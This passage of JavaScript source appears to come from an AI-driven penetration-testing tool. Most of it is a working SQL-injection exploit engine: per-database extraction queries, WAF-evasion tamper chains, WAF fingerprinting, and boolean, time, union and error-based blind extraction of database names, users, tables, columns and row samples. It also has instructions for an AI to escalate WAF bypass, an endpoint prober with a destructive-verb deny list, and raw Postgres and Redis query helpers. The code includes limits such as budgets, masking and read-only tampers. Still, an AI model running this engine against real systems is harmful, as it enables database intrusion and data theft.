    db: '(SELECT global_name FROM global_name)', ver: '(SELECT banner FROM v$version WHERE ROWNUM=1)', usr: '(SELECT user FROM dual)', curSchema: '(SELECT user FROM dual)',
    strlen: (e) => `LENGTH((${e}))`,
    charat: (e, p) => `ASCII(SUBSTR((${e}),${p},1))`,
    countTables: (sc) => `(SELECT COUNT(*) FROM all_tables WHERE owner=${sc})`,
    countCols: (t, sc) => `(SELECT COUNT(*) FROM all_tab_columns WHERE table_name=${t} AND owner=${sc})`,
    countRows: (t) => `(SELECT COUNT(*) FROM ${t})`,
    nthTable: (k, sc) => `(SELECT tn FROM (SELECT table_name tn,ROWNUM rn FROM all_tables WHERE owner=${sc} ORDER BY table_name) WHERE rn=${k + 1})`,
    nthCol: (k, t, sc) => `(SELECT cn FROM (SELECT column_name cn,ROWNUM rn FROM all_tab_columns WHERE table_name=${t} AND owner=${sc} ORDER BY column_id) WHERE rn=${k + 1})`,
    nthVal: (k, col, t) => `(SELECT v FROM (SELECT ${col} v,ROWNUM rn FROM ${t}) WHERE rn=${k + 1})`,
    errWrap: null, errRe: null, timeIf: null,
    strConst: proveChrOra, supportsErr: false, supportsUnion: false,
  },
  sqlite: {
    db: "'main'", ver: 'sqlite_version()', usr: null, curSchema: null,
    strlen: (e) => `LENGTH((${e}))`,
    charat: (e, p) => `UNICODE(SUBSTR((${e}),${p},1))`,
    countTables: () => `(SELECT COUNT(*) FROM sqlite_master WHERE type=${proveCharSqlite('table')})`,
    countCols: (t) => `(SELECT COUNT(*) FROM pragma_table_info(${t}))`,
    countRows: (t) => `(SELECT COUNT(*) FROM ${t})`,
    nthTable: (k) => `(SELECT name FROM sqlite_master WHERE type=${proveCharSqlite('table')} ORDER BY name LIMIT 1 OFFSET ${k})`,
    nthCol: (k, t) => `(SELECT name FROM pragma_table_info(${t}) ORDER BY cid LIMIT 1 OFFSET ${k})`,
    nthVal: (k, col, t) => `(SELECT ${col} FROM ${t} LIMIT 1 OFFSET ${k})`,
    errWrap: null, errRe: null, timeIf: null,
    strConst: proveCharSqlite, supportsErr: false, supportsUnion: false,
  },
};

// 只读 WAF tamper(全部保持读语义,不越只读红线):关键字大小写 / 空格→/**/ / MySQL 版本内联 / =→LIKE
const PROVE_KEYWORDS = /\b(SELECT|UNION|FROM|WHERE|AND|OR|SLEEP|COUNT|TABLE|TABLES|COLUMN|COLUMNS|SCHEMA|DATABASE|VERSION|CURRENT_USER|USER|SUBSTRING|SUBSTR|ASCII|UNICODE|LENGTH|LEN|CONCAT|EXTRACTVALUE|UPDATEXML|CASE|WHEN|THEN|ELSE|END|LIMIT|OFFSET|ORDER|BY|INFORMATION_SCHEMA|IF|CAST|CONVERT|CHR|CHAR|MID|FETCH|NEXT|ROWS|ONLY|PG_SLEEP|DBMS_PIPE)\b/gi;
const PROVE_TAMPERS = {
  randomcase: (s) => s.replace(PROVE_KEYWORDS, (m) => m.split('').map((c, i) => (i % 2 ? c.toLowerCase() : c.toUpperCase())).join('')),
  space2comment: (s) => s.replace(/ +/g, '/**/'),
  versioned: (s) => s.replace(PROVE_KEYWORDS, (m) => `/*!50000${m}*/`),
  equal2like: (s) => s.replace(/([^<>!=])=([^=])/g, '$1 LIKE $2'),
  gt2between: (s) => s.replace(/>\s*(\d+)/g, ' NOT BETWEEN 0 AND $1'), // 绕 `>` 拦截:x>=0 时 x>N ⟺ x NOT BETWEEN 0 AND N(盲注比较等价,COUNT/ASCII/LENGTH 恒非负)
};
function applyProveTampers(core, list) { let s = core; for (const t of (list || [])) if (PROVE_TAMPERS[t]) s = PROVE_TAMPERS[t](s); return s; }
function proveWafBlocked(baselineR, r) {
  if (!r) return false;
  const bt = (x) => (!x ? '' : (x.error ? String(x.error) : (typeof x.data === 'string' ? x.data : JSON.stringify(x.data || ''))));
  const s = r.status || 0, bStatus = baselineR ? (baselineR.status || 0) : 0;
  const body = bt(r), bBody = bt(baselineR);
  const wafCodes = [403, 406, 412, 501, 502, 999];
  const sig = /(web application firewall|mod_security|forbidden|access denied|not acceptable|request rejected|blocked by|illegal request|请求被拦截|拦截|安全狗|云锁|安全防护|安全检测|加速乐|奇安信|绿盟|nsfocus|请求可能含有不安全)/i;
  if (wafCodes.includes(s) && !wafCodes.includes(bStatus)) return true;
  if (sig.test(body) && !sig.test(bBody)) return true;
  return false;
}
// 拦截特征提取:回报给 AI 判 WAF 类型、自己决定怎么绕
function proveWafSignature(r) {
  if (!r) return null;
  const body = r.error ? String(r.error) : (typeof r.data === 'string' ? r.data : JSON.stringify(r.data || ''));
  const sig = /(web application firewall|mod_security|forbidden|access denied|not acceptable|request rejected|illegal request|请求被拦截|拦截|安全狗|云锁|安全防护|安全检测|加速乐|奇安信|绿盟|nsfocus|请求可能含有不安全)/i;
  const m = body.match(sig);
  return { status: r.status || 0, hit: m ? m[0] : null, snippet: body.slice(0, 160) };
}

async function sqliProvePoc(args) {
  const {
    request, marker = 'x9INJx9', origValue, context = 'string', dbHint = 'mysql', technique = 'auto',
    intents = ['fingerprint', 'count-tables'], targetTable, targetSchema,
    maxCountBits = 40, maxStrLen = 64, listLimit = 10,
    allowSampleProof = false, maxRows = 1, maxCols = 4,
    requestBudget: requestedBudget = 3000, rateLimit, timeout = 15000, allowInsecure = true, proxy,
    wafBypass = true, tampers,
  } = args || {};

  if (!request || !request.url) return { error: 'request{method,url,headers?,body?,contentType?} required (注入位放 marker)' };
  try { new URL(request.url); } catch { return { error: 'invalid request URL', summary: { requests: 0 } }; }
  const { deferReason, requestBudget: executionBudget, execution } = reviewProbeExecution(request);
  if (deferReason) return { status: 'deferred', reason: deferReason, summary: { requests: 0, requestAttempts: 0, budgetHit: false }, execution };
  if (!Number.isSafeInteger(requestedBudget) || requestedBudget < 1) return { error: 'requestBudget must be a positive integer', summary: { requests: 0 } };
  const requestBudget = Math.min(requestedBudget, executionBudget);
  if (origValue === undefined || origValue === null) return { error: 'origValue required (注入位原始值,拼进闭合,如 alice 或 1)' };
  const D = PROVE_DIALECT[dbHint]; if (!D) return { error: `unsupported dbHint: ${dbHint}` };

  // marker 定位 + place(按所在位置编码)
  const method = String(request.method || 'GET').toUpperCase();
  const baseUrl = request.url, baseHeaders = { ...(request.headers || {}) }, baseBody = request.body || '';
  const ct = String(request.contentType || baseHeaders['Content-Type'] || baseHeaders['content-type'] || '').toLowerCase();
  const inUrl = baseUrl.includes(marker), inBody = String(baseBody).includes(marker);
  const hdrKey = Object.keys(baseHeaders).find((k) => String(baseHeaders[k]).includes(marker));
  if (!inUrl && !inBody && !hdrKey) return { error: `marker "${marker}" 未出现在 request 的 url/body/headers 中(把它放到注入位)` };
  const place = (payload) => {
    let u = baseUrl, b = String(baseBody); const h = { ...baseHeaders };
    if (inUrl) u = u.split(marker).join(encodeURIComponent(payload));
    if (inBody) { let enc = payload; if (ct.includes('json')) enc = JSON.stringify(payload).slice(1, -1); else if (ct.includes('form')) enc = encodeURIComponent(payload); b = b.split(marker).join(enc); }
    if (hdrKey) h[hdrKey] = String(h[hdrKey]).split(marker).join(payload);
    return { method, url: u, headers: h, body: b, contentType: request.contentType };
  };

  // send + 预算 + 计时(节流放计时外)
  const rlGap = Number(rateLimit) > 0 ? 1000 / Number(rateLimit) : 0;
  let reqCount = 0, budgetHit = false;
  let proofStage = 'not-executed', baselineUsable = false, extractionIncomplete = false, extractionError = null;
  const requestEvidence = [];
  const incompleteResponses = [];
  const sampleResponseOmitted = intents.includes('sample-proof') && allowSampleProof;
  const send = async (payload) => {
    if (reqCount >= requestBudget) { budgetHit = true; throw new Error('request budget exhausted'); }
    const rq = place(payload);
    reqCount++;
    if (rlGap) await sleep(rlGap);
    const t0 = Date.now();
    const r = await sendHttpRequest({ ...rq, rateLimit: undefined, timeout, allowInsecure, proxy, followRedirects: false, maxRedirects: 0, maxBytes: 65536 });
    const ms = Date.now() - t0;
    const evidenceIndex = requestEvidence.length;
    requestEvidence.push({ phase: proofStage, payload, request: rq, response: sampleResponseOmitted ? { ...r, data: '[sample-proof response omitted; see masked evidence.sample]', bodyEvidenceOmitted: true } : r, ms, responseQuality: probeResponseQuality(r) });
    return { r, ms, evidenceIndex };
  };
  const bodyText = (r) => { if (!r) return ''; if (r.error) return String(r.error); return typeof r.data === 'string' ? r.data : JSON.stringify(r.data || ''); };
  const requireResponse = (sent, options) => {
    const responseQuality = probeResponseQuality(sent.r, options);
    requestEvidence[sent.evidenceIndex].responseQuality = responseQuality;
    if (!responseQuality.usable) {
      incompleteResponses.push({ evidenceIndex: sent.evidenceIndex, phase: proofStage, issues: responseQuality.issues });
      const error = new Error(`Response is unusable for ${proofStage}: ${responseQuality.issues.join(', ')}`);
      error.code = 'PROOF_RESPONSE_INCOMPLETE'; error.evidenceIndex = sent.evidenceIndex;
      throw error;
    }
    return sent;
  };
  const rethrowIncomplete = error => { if (error.code === 'PROOF_RESPONSE_INCOMPLETE' || budgetHit) throw error; };
  const unknownValue = (error, channel) => {
    extractionIncomplete = true;
    extractionError ||= error;
    return { value: null, channel, status: 'unknown', note: error.message, ...(error.evidenceIndex !== undefined ? { responseEvidenceIndex: error.evidenceIndex } : {}) };
  };

  // wrap:{prefix(含 origValue+闭合), core(骨架,只对 core 做 tamper), suffix(尾注释,永不 tamper)}
  // 注释符必须独立于 tamper:space2comment 会把 `-- -` 的空格换成 `--/**/-`,而 MySQL 行注释要求 `--` 后跟空白,
  // 被打断后真实库也会语法错——故 cmt 单独拼在最后,tamper 只作用于注入逻辑段,不碰 origValue、也不碰注释。
  const isStr = context === 'string';
  const q = isStr ? "'" : '';
  const cmt = isStr ? ' -- -' : '';
  const wrapBool = (cond) => ({ prefix: `${origValue}${q}`, core: ` AND (${cond})`, suffix: cmt });
  const wrapRaw = (exprSql) => ({ prefix: `${origValue}${q}`, core: ` AND ${exprSql}`, suffix: cmt });
  const wrapUnion = (cols) => ({ prefix: `${origValue}${q}`, core: ` UNION SELECT ${cols}`, suffix: cmt });
  const wrapTime = (cond, s) => ({ prefix: `${origValue}${q}`, core: ` AND ${D.timeIf(cond, s)}`, suffix: cmt });

  let activeTamper = [];
  const buildPayload = (w) => w.prefix + applyProveTampers(w.core, activeTamper) + (w.suffix || '');
  const sendW = (w) => send(buildPayload(w));

  try {
  proofStage = 'baseline';
  const baseline = (await send(String(origValue))).r;
  const baselineSignals = businessResponseSignals(baseline);
  baselineUsable = baselineSignals.baselineUsable && !matchSqlError(bodyText(baseline));
  if (!baselineUsable) return {
    status: 'baseline-rejected', summary: { requests: reqCount, requestAttempts: reqCount, baselineUsable, budgetHit },
    reason: 'Baseline is a transport failure, explicit business refusal, redirect, truncated response or error signature; do not calibrate/extract.',
    execution, requestEvidence,
  };
  proofStage = 'calibration';

  // tamper 候选:手动指定 > 关闭绕过(只裸打) > 内置由轻到重
  let tamperCandidates;
  if (Array.isArray(tampers) && tampers.length) tamperCandidates = [tampers];
  else if (!wafBypass) tamperCandidates = [[]];
  else {
    tamperCandidates = [[], ['randomcase'], ['space2comment'], ['randomcase', 'space2comment'], ['equal2like', 'space2comment', 'randomcase'], ['gt2between', 'space2comment'], ['gt2between', 'randomcase', 'space2comment']];
    if (dbHint === 'mysql') { tamperCandidates.push(['versioned'], ['randomcase', 'versioned', 'space2comment'], ['gt2between', 'versioned', 'randomcase', 'space2comment']); }
  }

  // 标定:挑一套能过 WAF 的 tamper + 建立判定信道(boolean/time)。全过程透明记入 waf.attempts,便于 AI 自己主导绕过决策
  const waf = { detected: false, activeTamper: [], triedTampers: tamperCandidates.length, blockedAll: true, attempts: [], note: '', guidance: '' };
  let calib = null, blockedAll = true;
  for (const cand of tamperCandidates) {
    activeTamper = cand;
    const rt = await sendW(wrapBool('1=1')), rf = await sendW(wrapBool('1=2'));
    const blocked = proveWafBlocked(baseline, rt.r) || proveWafBlocked(baseline, rf.r);
    const att = { tampers: cand.slice(), blocked, status: rt.r.status || 0, len: bodyText(rt.r).length };
    if (blocked) { att.signature = proveWafSignature(rt.r) || proveWafSignature(rf.r); waf.attempts.push(att); continue; } // 仍被拦,记特征,换下一套
    requireResponse(rt); requireResponse(rf);
    blockedAll = false;
    if (cand.length) waf.detected = true; // 裸打被拦、靠 tamper 才过 → WAF 存在
    const lt = bodyText(rt.r).length, lf = bodyText(rf.r).length, st = rt.r.status || 0, sf = rf.r.status || 0;
    if (technique !== 'time') {
      if (st !== sf) calib = { channel: 'boolean-status', test: async (c) => requireResponse(await sendW(wrapBool(c))).r.status === st };
      else if (Math.abs(lt - lf) / Math.max(lt, 1) > 0.03) { const mid = (lt + lf) / 2, trueBig = lt > lf; calib = { channel: 'boolean-len', test: async (c) => { const L = bodyText(requireResponse(await sendW(wrapBool(c))).r).length; return trueBig ? L >= mid : L <= mid; } }; }
    }
    if (!calib && technique !== 'boolean' && D.timeIf) {
      const s = 3, b2 = requireResponse(await send(String(origValue))), tt = requireResponse(await sendW(wrapTime('1=1', s)));
      if (tt.ms - b2.ms > s * 1000 * 0.6) calib = { channel: 'time', test: async (c) => (requireResponse(await sendW(wrapTime(c, s))).ms - b2.ms) > s * 1000 * 0.6 };
    }
    att.differentiable = !!calib; att.channel = calib ? calib.channel : null;
    waf.attempts.push(att);
    activeTamper = cand; waf.activeTamper = cand;
    break;
  }
  waf.blockedAll = blockedAll;
  if (blockedAll) {
    waf.detected = true;
    waf.note = wafBypass ? `内置 ${tamperCandidates.length} 套 tamper 仍全被拦(逐套特征见 waf.attempts)` : 'wafBypass=false,未尝试绕过';
    waf.guidance = 'AI 接手绕过:①看 attempts[].signature 判 WAF 类型/拦的是啥;②用 tampers 传自定义链(randomcase/space2comment/versioned/equal2like/gt2between 现场组合);③或在调用层换注入位置(把 marker 从 query 挪到 header/path/json 深层)、换 Content-Type(form↔json↔xml)、payload 再套一层编码(hex/双URL/CJK折叠)后重调;④仍拦按 waf-bypass.md / ghost-bits-cast-test.md 手工升级,写清「绕了哪几种仍拦」再判死。';
  } else if (waf.detected) {
    waf.guidance = `裸打被拦,已用 tamper [${waf.activeTamper.join(',')}] 绕过并锁定后续全部取证请求;如需更隐蔽可自定义 tampers 重调。`;
  }

  // error / union 信道可用性(按 technique 限制)
  let errAvail = false, unionInfo = null;
  const allowErr = (technique === 'auto' || technique === 'error') && D.supportsErr && D.errWrap && !blockedAll;
  const allowUnion = (technique === 'auto' || technique === 'union') && D.supportsUnion && !blockedAll;
  const extractErr = (b) => { if (!D.errRe) return null; const m = b.match(D.errRe); if (!m) return null; const v = m.slice(1).find((x) => x !== undefined); return v !== undefined ? v : null; };
  const tryError = async (exprSql) => { const sent = await sendW(wrapRaw(D.errWrap(exprSql))); const r = requireResponse(sent, { allowHttpError: !!matchSqlError(bodyText(sent.r)), allowSqlError: true }).r; if (proveWafBlocked(baseline, r)) return null; return extractErr(bodyText(r)); };
  if (allowErr) { try { errAvail = (await tryError(D.ver)) != null; } catch (e) { rethrowIncomplete(e); } }
  const tryUnionSetup = async () => {
    const mk = 'Zq7x';
    for (let n = 1; n <= 12; n++) {
      const cols = Array.from({ length: n }, (_, i) => D.strConst(mk + i));
      const sent = await sendW(wrapUnion(cols.join(',')));
      const r = requireResponse(sent, { allowHttpError: !!matchSqlError(bodyText(sent.r)), allowSqlError: true }).r;
      if (proveWafBlocked(baseline, r)) return null;
      const b = bodyText(r);
      if (matchSqlError(b)) continue;
      for (let i = 0; i < n; i++) if (b.includes(mk + i)) return { ncol: n, vis: i };
    }
    return null;
  };
  if (allowUnion) { try { unionInfo = await tryUnionSetup(); } catch (e) { rethrowIncomplete(e); } }
  const unionGet = async (exprSql) => { if (!unionInfo) return null; const cols = Array.from({ length: unionInfo.ncol }, (_, i) => (i === unionInfo.vis ? D.concatMark(exprSql) : '1')); const b = bodyText(requireResponse(await sendW(wrapUnion(cols.join(',')))).r); const m = b.match(/~([^~]+)~/); return m ? m[1] : null; };

  // 盲注(用 calib.test)——零泄露基座:连一个字节真实数据都不回显,靠真假翻转二分
  const blindInt = async (exprSql, bits) => {
    if (!calib) return { value: null, note: 'no blind channel' };
    let lo = 0, hi = Math.pow(2, bits);
    if (await calib.test(`${exprSql}>${hi}`)) return { value: null, note: `>2^${bits}` };
    while (lo < hi) { const mid = Math.floor((lo + hi) / 2); if (await calib.test(`${exprSql}>${mid}`)) lo = mid + 1; else hi = mid; }
    return { value: lo };
  };
  const blindStr = async (exprSql, maxLen) => {
    if (!calib) return { value: null };
    const lenR = await blindInt(D.strlen(exprSql), 8);
    if (lenR.value == null) return { value: null, note: lenR.note };
    const len = Math.min(lenR.value, maxLen);
    let s = ''; for (let i = 1; i <= len; i++) { const a = await blindInt(D.charat(exprSql, i), 8); if (a.value == null) return { value: null, note: a.note }; s += String.fromCharCode(a.value); }
    return { value: s, truncated: (lenR.value || 0) > maxLen };
  };

  // 统一 getter:信道优先级 error > union > blind
  // Missing markers and invalid counts are unknown, never coerced into extracted values.
  const parseCount = value => {
    if (value == null || !/^\d+$/.test(String(value).trim())) return null;
    const n = Number(value);
    return Number.isSafeInteger(n) && n >= 0 ? n : null;
  };
  const getNum = async (exprSql) => {
    let channel = 'none';
    if (extractionError) return unknownValue(extractionError, channel);
    try {
      if (errAvail) { channel = 'error'; const n = parseCount(await tryError(exprSql)); if (n !== null) return { value: n, channel }; }
      if (unionInfo) { channel = 'union'; const n = parseCount(await unionGet(exprSql)); if (n !== null) return { value: n, channel }; }
      if (calib) { channel = calib.channel; const r = await blindInt(exprSql, maxCountBits); if (r.value !== null) return { value: r.value, channel, note: r.note }; throw new Error(r.note || 'Count is unknown'); }
      throw new Error('No usable count was extracted');
    } catch (error) { return unknownValue(error, channel); }
  };
  const getStr = async (exprSql) => {
    let channel = 'none';
    if (extractionError) return unknownValue(extractionError, channel);
    try {
      if (errAvail) { channel = 'error'; const v = await tryError(exprSql); if (v != null) return { value: v, channel }; }
      if (unionInfo) { channel = 'union'; const v = await unionGet(exprSql); if (v != null) return { value: v, channel }; }
      if (calib) { channel = calib.channel; const r = await blindStr(exprSql, maxStrLen); if (r.value !== null) { if (r.truncated) extractionIncomplete = true; return { value: r.value, channel, truncated: r.truncated }; } throw new Error(r.note || 'String is unknown'); }
      throw new Error('No usable string was extracted');
    } catch (error) { return unknownValue(error, channel); }
  };

  const schemaExpr = targetSchema ? D.strConst(targetSchema) : (D.curSchema || 'null');
  let tableIdent = null, tableConst = null, identErr = null;
  if (targetTable) { try { tableIdent = proveIdent(targetTable); tableConst = D.strConst(targetTable); } catch (e) { identErr = e.message; } }
  const has = (x) => intents.includes(x);
  const evidence = {};
  proofStage = 'extraction';
  try {
    if (has('fingerprint')) evidence.fingerprint = { database: await getStr(D.db), version: await getStr(D.ver), user: D.usr ? await getStr(D.usr) : { value: null, channel: 'n/a' } };
    if (has('count-tables')) evidence.tableCount = D.countTables ? await getNum(D.countTables(schemaExpr)) : { value: null, note: 'dialect 无 countTables' };
    if (has('count-rows')) evidence.rowCount = identErr ? { error: identErr } : (!tableIdent ? { error: '需 targetTable' } : await getNum(D.countRows(tableIdent)));
    if (has('count-columns')) evidence.columnCount = identErr ? { error: identErr } : (!tableConst ? { error: '需 targetTable' } : (D.countCols ? await getNum(D.countCols(tableConst, schemaExpr)) : { value: null }));
    if (has('list-tables')) {
      const c = await getNum(D.countTables(schemaExpr));
      const names = c.value == null ? null : [];
      if (names) for (let k = 0; k < Math.min(c.value, listLimit); k++) names.push((await getStr(D.nthTable(k, schemaExpr))).value);
      evidence.tables = { total: c.value, listed: names, channel: c.channel, limitedTo: listLimit, more: c.value == null ? null : c.value > listLimit, ...(c.value == null || names?.includes(null) ? { status: 'unknown', note: c.note || 'Metadata extraction incomplete' } : {}) };
    }
    if (has('list-columns')) {
      if (identErr) evidence.columns = { error: identErr };
      else if (!tableConst) evidence.columns = { error: '需 targetTable' };
      else {
        const c = D.countCols ? await getNum(D.countCols(tableConst, schemaExpr)) : unknownValue(new Error('No column-count channel'), 'none');
        const names = c.value == null ? null : [];
        if (names) for (let k = 0; k < Math.min(c.value, listLimit); k++) names.push((await getStr(D.nthCol(k, tableConst, schemaExpr))).value);
        evidence.columns = { total: c.value, listed: names, more: c.value == null ? null : c.value > listLimit, ...(c.value == null || names?.includes(null) ? { status: 'unknown', note: c.note || 'Metadata extraction incomplete' } : {}) };
      }
    }
    if (has('sample-proof')) {
      if (!allowSampleProof) evidence.sample = { blocked: '红线默认关(allowSampleProof=false):只证元数据+计数,不读真实行值。确需 1 行打码样本 → allowSampleProof:true' };
      else if (identErr) evidence.sample = { error: identErr };
      else if (!tableIdent) evidence.sample = { error: '需 targetTable' };
      else {
        const rowsCap = Math.min(Math.max(1, maxRows), 1), colsCap = Math.min(Math.max(1, maxCols), 4);
        const cc = D.countCols ? await getNum(D.countCols(tableConst, schemaExpr)) : unknownValue(new Error('No column-count channel'), 'none');
        if (cc.value == null) evidence.sample = { status: 'unknown', columnCount: cc, columns: null, rows: null };
        else {
          const nc = Math.min(cc.value, colsCap), cols = [], rows = [];
          for (let k = 0; k < nc; k++) { const cn = (await getStr(D.nthCol(k, tableConst, schemaExpr))).value; if (cn) cols.push(cn); }
          if (!extractionError && cols.length) for (let r = 0; r < rowsCap; r++) {
            const rec = {};
            for (const col of cols) { const ci = proveIdentSafe(col); if (!ci) continue; const value = (await getStr(D.nthVal(r, ci, tableIdent))).value; rec[col] = value == null ? null : proveMask(value); }
            rows.push(rec);
          }
          evidence.sample = { note: '红线内样本:最多 maxRows×maxCols(硬顶 1×4),全字段强制打码——只证「能读到真实数据」,不泄露完整值', columns: cols, rows, ...(extractionError ? { status: 'unknown' } : {}) };
        }
      }
    }
  } catch (e) { extractionIncomplete = true; evidence._error = `提取中断: ${e.message}${budgetHit ? ' (请求预算耗尽,调大 requestBudget)' : ''}`; }

  return {
    status: budgetHit ? 'partial-budget' : extractionIncomplete ? 'partial-response' : 'completed',
    summary: { dbHint, context, comparisonChannel: calib ? calib.channel : (errAvail ? 'error' : (unionInfo ? 'union' : 'none')), channelsAvailable: { error: errAvail, union: !!unionInfo, blind: calib ? calib.channel : false }, requests: reqCount, requestAttempts: reqCount, requestBudget, baselineUsable, budgetHit },
    execution, requestEvidence, incompleteResponses,
    note: 'Channel calibration and extracted values require independent SQL-semantic, identity and business-effect checks. baselineUsable is a transport/refusal filter, not verified business success. SQL payloads do not guarantee HTTP business safety; caller must restore the stated test object and verify its final state. Automatic redirects are disabled. With sample-proof enabled, response bodies are omitted from requestEvidence to preserve masking.',
    waf,
    redline: '受控最小取证:仅结构化 intent(库名/版本/user + 表/行/列 COUNT + 元数据名),无自由 SQL 口子、无批量 dump;COUNT 走盲注二分「一字节真实数据不读」即证规模;真实行值仅 sample-proof(默认关)且硬顶 1行×4列强制打码。WAF 绕过只用保持读语义的 tamper。',
    evidence,
  };
  } catch (error) {
    return { status: budgetHit ? 'partial-budget' : error.code === 'PROOF_RESPONSE_INCOMPLETE' ? 'partial-response' : 'failed', error: error.message, phase: proofStage,
      summary: { requests: reqCount, requestAttempts: reqCount, requestBudget, baselineUsable, budgetHit },
      execution, requestEvidence, incompleteResponses, note: 'Stopped before completing proof; retained sent evidence does not establish injection or successful business verification. Caller must execute restoration and final-state verification for controlled writes.' };
  }
}

// 删除/更改/撤销/停用类动词——会不可逆改动(他人)数据。probeEndpoints 是批量并发发现，保证不了"先加后删自己的/改回原值"的配对回滚，
// 故这类路径只【识别】不【自动探测】(deferred)，转交 sendConcurrentRequests 按可逆纪律受控验证(删=自己可重建或双账户;改=改前记原值改后改回)。
// create/add/insert/new/save/upload/import/register 不在此启发式表。调用方仍须核实其实际效果；GET 也可能写状态，名称不保证可恢复。
const PROBE_DESTRUCTIVE_VERBS = new Set([
  'delete', 'del', 'remove', 'rm', 'destroy', 'drop', 'truncate', 'purge', 'erase', 'wipe', 'clear',
  'update', 'modify', 'edit', 'alter', 'rename', 'replace', 'set', 'change', 'patch',
  'reset', 'revoke', 'disable', 'deactivate', 'cancel', 'kill', 'stop', 'restart', 'ban', 'block', 'close', 'lock', 'logout', 'logoff'
]);
// 拆驼峰 + 按非字母切词，任一词命中删改动词即判为破坏性接口（宁可多识别：误判只让它走受控通道，绝不误批量删改真实数据）。
function pathIsDestructive(path) {
  const spaced = String(path).replace(/([a-z0-9])([A-Z])/g, '$1 $2');
  const tokens = spaced.toLowerCase().split(/[^a-z]+/).filter(Boolean);
  return tokens.some(t => PROBE_DESTRUCTIVE_VERBS.has(t));
}

// 智能端点探测：候选由调用方(AI)按站点特点生成；工具只做并发发送 + 软404校准 + 判命中，不内置字典。
async function probeEndpoints(args) {
  const {
    baseUrl, paths = [], method = 'GET', headers = {}, concurrency = 5, rateLimit = 10,
    timeout = 15000, statusAllow, calibrate = true, allowInsecure = false, proxy
  } = args;
  if (!baseUrl) return { error: 'baseUrl is required' };
  // 内容发现仅开放常规查询方法；调用方仍须排除承载请求的业务副作用。
  const SAFE_METHODS = ['GET', 'HEAD', 'OPTIONS'];
  const m = String(method || 'GET').toUpperCase();
  if (!SAFE_METHODS.includes(m)) {
    return { error: `probeEndpoints content discovery refuses method ${m}; only GET/HEAD/OPTIONS without a body are allowed. These methods still require business-effect review before supplying candidates.` };
  }
  if (!Array.isArray(paths) || paths.length === 0) {
    return {
      error: 'Provide paths[] — AI-generated candidate endpoints. This tool ships no wordlist by design.',
      hint: 'Derive candidates from the site itself: endpoints seen in captured traffic / JS / the must-hit ledger / pages, then infer version rollbacks, CRUD verbs, admin/internal variants, sibling resources, common infra (/actuator,/swagger.json,/.git/config).'
    };
  }

  const allow = Array.isArray(statusAllow) && statusAllow.length ? statusAllow : [200, 201, 204, 301, 302, 307, 401, 403, 405];
  const base = String(baseUrl).replace(/\/+$/, '');
  const join = p => base + (String(p).startsWith('/') ? '' : '/') + String(p);
  const hit1 = url => sendHttpRequest({ method: m, url, headers, timeout, rateLimit, allowInsecure, proxy, maxRedirects: 0, maxBytes: 16384 });

  // 软404校准：先打随机不存在路径，记录其 status+length 作为伪命中指纹
  const soft = [];
  if (calibrate) {
    for (let i = 0; i < 2; i++) {
      const rnd = '/aptmcp_nope_' + Math.random().toString(36).slice(2, 12) + (i ? '.html' : '');
      const r = await hit1(join(rnd));
      if (!r.error) soft.push({ status: r.status, len: String(r.data || '').length });
    }
  }
  // 软404 判定偏严（宁漏勿杀：错过一个假命中，好过误杀一个真实端点）：状态相同且长度差 ≤ max(8字节, 3%)
  const isSoft404 = (status, len) => soft.some(s => s.status === status && Math.abs(len - s.len) <= Math.max(8, s.len * 0.03));

  // 并发探测（worker 池）
  const results = [];
  let idx = 0;
  const worker = async () => {
    while (idx < paths.length) {
      const p = paths[idx++];
      const url = join(p);
      // 破坏性端点（delete/update/remove/reset/... 删改撤停）即便 GET 也可能真触发副作用 → 只识别不自动探测，转交 sendConcurrentRequests 按可逆纪律验证
      if (pathIsDestructive(p)) { results.push({ path: p, url, deferred: 'destructive-endpoint', hit: false, note: 'delete/update/… endpoint — not auto-probed; verify via sendConcurrentRequests under reversible discipline (delete only self-created or 2-account; update must record original value then revert)' }); continue; }
      const r = await hit1(url);
      if (r.error) { results.push({ path: p, url, error: r.error, hit: false }); continue; }
      const len = String(r.data || '').length;
      const loc = r.headers && (r.headers.location || r.headers.Location);
      const soft404 = isSoft404(r.status, len);
      const hit = allow.includes(r.status) && !soft404;
      results.push({ path: p, url, status: r.status, length: len, ...(loc ? { redirect: loc } : {}), ...(soft404 ? { soft404: true } : {}), hit });
    }
  };
  await Promise.all(Array.from({ length: Math.max(1, Math.min(concurrency, paths.length)) }, worker));

  results.sort((a, b) => (b.hit ? 1 : 0) - (a.hit ? 1 : 0) || (a.status || 999) - (b.status || 999));
  return {
    baseUrl: base,
    total: paths.length,
    hits: results.filter(r => r.hit).length,
    deferred: results.filter(r => r.deferred).length,
    soft404Baseline: soft,
    results
  };
}

// PostgreSQL
async function queryPostgres(args) {
  const { host, port = 5432, database, username, password, query, timeout = 10000 } = args;
  if (!host) return { error: 'host is required' };

  try {
    const { Client } = await import('pg');
    const client = new Client({
      host, port, database, user: username, password: password != null ? String(password) : undefined, connectionTimeoutMillis: timeout
    });
    await client.connect();
    const result = await client.query(query);
    await client.end();
    return {
      rows: result.rows,
      rowCount: result.rowCount,
      fields: result.fields.map(f => ({ name: f.name, type: f.dataTypeID }))
    };
  } catch (error) {
    return { error: error.message };
  }
}

async function listPostgresTables(args) {
  const { host, port = 5432, database, username, password, schema = 'public' } = args;
  // schema is interpolated into SQL — reject anything that isn't a plain identifier
  if (!/^[A-Za-z_][A-Za-z0-9_]*$/.test(schema)) {
    return { error: `Invalid schema name: ${schema}` };
  }

  const query = `
    SELECT table_name, table_type
    FROM information_schema.tables
    WHERE table_schema = '${schema}'
    ORDER BY table_name
  `;

  return await queryPostgres({ host, port, database, username, password, query });
}

// Redis
function redisClientOptions(args) {
  const { host = '127.0.0.1', port = 6379, username, password, db = 0, timeout = 10000 } = args;
  const opts = { socket: { host, port, connectTimeout: timeout }, database: db || 0 };
  if (username) opts.username = username;              // Redis 6+ ACL user
  if (password != null) opts.password = String(password);
  return opts;
}
async function redisConnect(args) {
  const { createClient } = await import('redis');
  const timeout = Number(args?.timeout) || 10000;
  const client = createClient(redisClientOptions(args));
  client.on('error', () => {});                        // swallow async 'error' so it can't crash the process
  // node-redis reconnect strategy can outlive our timeout — race connect against a hard cap
  await Promise.race([
    client.connect(),
    new Promise((_, reject) => setTimeout(() => reject(new Error(`Redis connect timeout after ${timeout}ms`)), timeout + 1000))
  ]);
  return client;
}
async function redisCommand(args) {
  const { command = [] } = args;
  let client;
  try {
    client = await redisConnect(args);
    const result = await client.sendCommand(command.map(String));
    return { result: JSON.stringify(result) };
  } catch (error) {
    return { error: error.message };
  } finally {
    if (client) { try { await client.quit(); } catch {} }
  }
}

async function redisKeys(args) {
